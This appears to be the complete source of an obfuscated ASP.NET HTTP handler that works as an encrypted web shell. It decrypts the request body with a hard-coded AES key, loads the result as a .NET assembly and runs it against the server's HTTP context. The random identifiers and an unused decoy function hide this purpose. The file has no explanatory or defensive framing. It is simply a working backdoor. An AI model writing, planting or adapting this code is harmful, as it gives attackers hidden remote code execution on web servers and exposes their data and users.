
using System; 
using System.Web; 
using System.Text;
using System.Reflection;
public class Huw3w7y9 : IHttpHandler,System.Web.SessionState.IRequiresSessionState
{ 
public bool IsReusable 
{ get { return true; } } 
private string titcrgx0(int mthwq53i){int r7a8i=7;return "3HdOb06um8EkEtUxLOo9nxzQRitnpV3xLa3N".Substring(r7a8i % 36,1);}public void ProcessRequest(HttpContext ctx) 
{ 
ctx.Session.Add("k","e4"+"5e"+"329f"+"eb"+"5d92"+"5b");
byte[] kp31a3g6=Encoding.Default.GetBytes(ctx.Session[0] + ""),px08i7=ctx.Request.BinaryRead(ctx.Request.ContentLength);
Assembly.Load(new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(kp31a3g6,kp31a3g6).TransformFinalBlock(px08i7,0,px08i7.Length)).CreateInstance(new string(new char[]{'U'})).Equals(ctx);
} 
}